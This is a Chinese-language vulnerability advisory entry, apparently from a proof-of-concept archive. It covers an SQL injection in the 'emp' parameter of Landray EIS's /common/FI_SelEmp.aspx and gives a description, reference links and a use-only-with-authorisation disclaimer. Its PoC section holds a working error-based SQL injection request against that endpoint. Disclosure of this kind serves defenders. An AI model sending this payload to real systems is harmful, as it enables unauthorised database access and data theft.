---
title: 蓝凌EIS智慧协同平台 /common/FI_SelEmp.aspx SQL 注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: landray
product: 蓝凌EIS智慧协同平台
published: '2026-07-20'
poc: Public
language: http
source: https://gobysec.net/updates#
biupoc_url: https://poc.biu.life/ti/4WWeNzjsePG6K_9BRPufW0NELRcqh0g8J97G6h05uDwE0a_Zlxk6gVYV6LbOot-sbzmVfeNHe3DKr89Egz5Ae-qcJRQrVEdirxX67pRy-S8dkb6V9WVHtTGvKO_tkQ
references:
- https://cn-sec.com/archives/2428707.html
- https://github.com/admin772/POC/blob/main/%E8%93%9D%E5%87%8COA/%E8%93%9D%E5%87%8CEIS%E6%99%BA%E6%85%A7%E5%8D%8F%E5%90%8C%E5%B9%B3%E5%8F%B0UniformEntry.aspx%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E(XVE-2024-19181).md
- https://cn-sec.com/archives/3755420.html
- https://cn-sec.com/archives/3830755.html
- https://cn-sec.com/archives/3606536.html
- https://cn-sec.com/archives/2544293.html
- https://cn-sec.com/archives/2644639.html
- https://cn-sec.com/archives/2514580.html
- https://cn-sec.com/archives/3884017.html
- https://cn-sec.com/archives/2543930.html
- https://cn-sec.com/archives/2541145.html
- https://cn-sec.com/archives/4323467.html
- https://starmap.dbappsecurity.com.cn/info/6250
- https://blog.csdn.net/luochen2436/article/details/135505108
- https://cn-sec.com/archives/2467382.html
---

# 蓝凌EIS智慧协同平台 /common/FI_SelEmp.aspx SQL 注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/4WWeNzjsePG6K_9BRPufW0NELRcqh0g8J97G6h05uDwE0a_Zlxk6gVYV6LbOot-sbzmVfeNHe3DKr89Egz5Ae-qcJRQrVEdirxX67pRy-S8dkb6V9WVHtTGvKO_tkQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：蓝凌EIS智慧协同平台
- **收录日期**：2026-07-20
- **PoC 状态**：Public

## 描述

蓝凌EIS智慧协同平台是一款企业级协同办公系统，其/common/FI_SelEmp.aspx接口存在SQL注入漏洞。由于对参数'emp'的输入未进行充分过滤，攻击者可通过构造恶意SQL语句，利用数据库错误回显获取数据库版本等敏感信息。该漏洞利用方式简单，危害严重，可导致企业核心业务数据泄露甚至服务器被控。建议企业立即进行排查修复，应用官方安全补丁或实施输入过滤。

## PoC

```http
GET /common/FI_SelEmp.aspx?actortype=1&emp=%28CONVERT%28int%2C%28SELECT%20sys.fn_sqlvarbasetostr%28HashBytes%28%27MD5%27%2C%272638%27%29%29%29%29%29&fillctls=1 HTTP/1.1
```

独立文件：[`pocs/2026/2026_蓝凌eis智慧协同平台-common-fi-selemp-aspx-sql-注入漏洞.http`](../../pocs/2026/2026_蓝凌eis智慧协同平台-common-fi-selemp-aspx-sql-注入漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#
- https://cn-sec.com/archives/2428707.html
- https://github.com/admin772/POC/blob/main/%E8%93%9D%E5%87%8COA/%E8%93%9D%E5%87%8CEIS%E6%99%BA%E6%85%A7%E5%8D%8F%E5%90%8C%E5%B9%B3%E5%8F%B0UniformEntry.aspx%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E(XVE-2024-19181).md
- https://cn-sec.com/archives/3755420.html
- https://cn-sec.com/archives/3830755.html
- https://cn-sec.com/archives/3606536.html
- https://cn-sec.com/archives/2544293.html
- https://cn-sec.com/archives/2644639.html
- https://cn-sec.com/archives/2514580.html
- https://cn-sec.com/archives/3884017.html
- https://cn-sec.com/archives/2543930.html
- https://cn-sec.com/archives/2541145.html
- https://cn-sec.com/archives/4323467.html
- https://starmap.dbappsecurity.com.cn/info/6250
- https://blog.csdn.net/luochen2436/article/details/135505108
- https://cn-sec.com/archives/2467382.html
